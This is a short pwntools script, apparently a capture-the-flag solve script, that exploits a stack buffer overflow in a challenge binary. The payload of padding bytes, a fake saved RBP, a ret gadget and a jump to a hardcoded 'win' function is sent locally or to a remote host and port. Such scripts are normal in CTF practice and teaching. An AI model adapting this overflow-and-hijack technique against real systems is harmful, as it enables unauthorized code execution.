from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = ["/usr/bin/python3", "./wrapper.py"]
# _path = ["./chall"]
context.binary = exe = ELF(_path[0], checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    new_rbp = 0x404430
    ret = 0x401261
    win = 0x401266
    payload = b'\x00\x00' + ('ô' * 135).encode() + p(new_rbp) + p(ret) + p(win)
    sla(b'bytes', payload)
    # sl(payload)
    check()

if __name__ == "__main__":
    main()
